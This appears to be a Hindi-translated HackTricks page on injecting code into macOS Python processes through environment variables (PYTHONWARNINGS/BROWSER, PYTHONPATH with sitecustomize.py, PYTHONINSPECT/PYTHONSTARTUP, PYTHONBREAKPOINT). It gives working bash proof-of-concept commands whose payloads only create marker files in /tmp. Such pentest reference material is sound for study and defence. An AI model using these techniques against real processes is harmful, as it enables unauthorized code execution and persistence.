# <span class="translation-source-anchor" id="macos-python-application-injection"></span>macOS Python एप्लिकेशन इंजेक्शन

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>`PYTHONWARNINGS` और `BROWSER` परिवेश चरों के माध्यम से

यदि कोई हमलावर Python प्रक्रिया के परिवेश को नियंत्रित कर सकता है, तो `PYTHONWARNINGS` और `BROWSER` का संयोजन, किसी गढ़े हुए चेतावनी विकल्प को संसाधित करते समय Python द्वारा `antigravity` मॉड्यूल आयात करने पर, कमांड निष्पादन को ट्रिगर कर सकता है। यह तकनीक `antigravity` द्वारा Python के `webbrowser` मॉड्यूल से URL खोलने पर निर्भर करती है; यह मॉड्यूल `BROWSER` परिवेश चर का उपयोग करता है।<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>`PYTHONPATH` और `sitecustomize.py` के माध्यम से

सामान्य स्टार्टअप के दौरान Python का `site` मॉड्यूल साइट-विशिष्ट पथ जोड़ता है और फिर `sitecustomize` नाम का मॉड्यूल आयात करने का प्रयास करता है। `PYTHONPATH` में सबसे पहले हमलावर के पढ़ सकने वाली निर्देशिका रखकर, प्रक्रिया के परिवेश को नियंत्रित करने वाला हमलावर Python से लक्ष्य स्क्रिप्ट से पहले पेलोड आयात करवा सकता है। `-S` फ़्लैग स्वचालित `site` आरंभीकरण को अक्षम करता है, जबकि पृथक मोड (`-I`) `PYTHONPATH` को अनदेखा करता है और `-s` तथा `-E` को निहित करता है।<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

विरासत में मिले `PYTHONPATH` के बजाय लिखने योग्य उपयोगकर्ता साइट के माध्यम से बने रहने के लिए, [Python की `.pth`, `.start` और `usercustomize` स्टार्टअप फ़ाइलें](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize) देखें।

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>स्क्रिप्ट के बाद `PYTHONINSPECT` और `PYTHONSTARTUP` के माध्यम से

CPython 3.13+ में, `PYTHONINSPECT=1` के साथ लॉन्च की गई स्क्रिप्ट पूरी होने पर एक इंटरैक्टिव सत्र शुरू करती है। यदि मानक इनपुट टर्मिनल है और PyREPL उपलब्ध है, तो वह सत्र लक्ष्य स्क्रिप्ट के **बाद** और प्रॉम्प्ट से पहले `PYTHONSTARTUP` द्वारा निर्दिष्ट फ़ाइल चलाता है। इसलिए, विरासत में मिले दोनों चरों और पढ़ी जा सकने वाली स्टार्टअप फ़ाइल को नियंत्रित करने वाला हमलावर, लक्ष्य प्रक्रिया की स्क्रिप्ट में बदलाव किए बिना उसमें कोड चला सकता है। यह स्क्रिप्ट के बाद सक्रिय होने वाला ट्रिगर है, सामान्य स्टार्टअप हुक नहीं।<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

पुराने CPython संस्करणों में, गैर-टर्मिनल मानक इनपुट के साथ, या जब `PYTHON_BASIC_REPL` मूल REPL को बाध्य करता है, तब यह क्रम स्टार्टअप फ़ाइल नहीं चलाता। `-E` और `-I`, `PYTHON*` चरों को अनदेखा करते हैं। इस तरीके पर निर्भर होने से पहले वास्तविक इंटरप्रेटर और टर्मिनल संदर्भ की जाँच करें।<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>`PYTHONBREAKPOINT` के माध्यम से

Python 3.7 (PEP 553) से, अंतर्निहित `breakpoint()` फ़ंक्शन `sys.breakpointhook` जिस ओर संकेत करता है, उसे आयात करके कॉल करता है; और उसका लक्ष्य **`PYTHONBREAKPOINT`** परिवेश चर (`package.module.callable`) से लिया जाता है। नामित मॉड्यूल को आयात करना और कॉल करने योग्य फ़ंक्शन को चलाना—दोनों ही सामान्यतः डीबगर खुलने से पहले होते हैं। इसलिए, किसी ऐसे प्रोसेस के परिवेश को नियंत्रित करने वाला हमलावर जो `breakpoint()` तक पहुँचता है (जो रखरखाव/डीबग स्क्रिप्टों में आम है, और कभी-कभी प्रोडक्शन पथों में भी रह जाता है), कोड निष्पादन हासिल कर लेता है।<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

`PYTHONWARNINGS`/`PYTHONPATH` के विपरीत, इसके लिए लक्ष्य को वास्तव में `breakpoint()` कॉल तक पहुँचना ज़रूरी है; लेकिन यह नामित मॉड्यूल के केवल **आयात के दुष्प्रभावों** के ज़रिए भी काम करता है (इसे किसी भी आयात किए जा सकने वाले मॉड्यूल की ओर इंगित करें — उदाहरण के लिए, `PYTHONPATH` में सबसे पहले रखे गए मॉड्यूल की ओर — जिसके शीर्ष-स्तरीय कोड से कोड चलता हो)। `PYTHONBREAKPOINT=0` सेट करने से हुक पूरी तरह अक्षम हो जाता है।



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [परिवेश चरों के साथ हैकिंग - elttam](https://www.elttam.com/blog/env/)
- [2] [साइट — साइट-विशिष्ट कॉन्फ़िगरेशन हुक](https://docs.python.org/3/library/site.html)
- [3] [Python कमांड-लाइन और परिवेश](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — अंतर्निहित breakpoint() और PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [CPython इंटरप्रेटर REPL डिस्पैच (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [CPython PyREPL स्टार्टअप-फ़ाइल निष्पादन (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
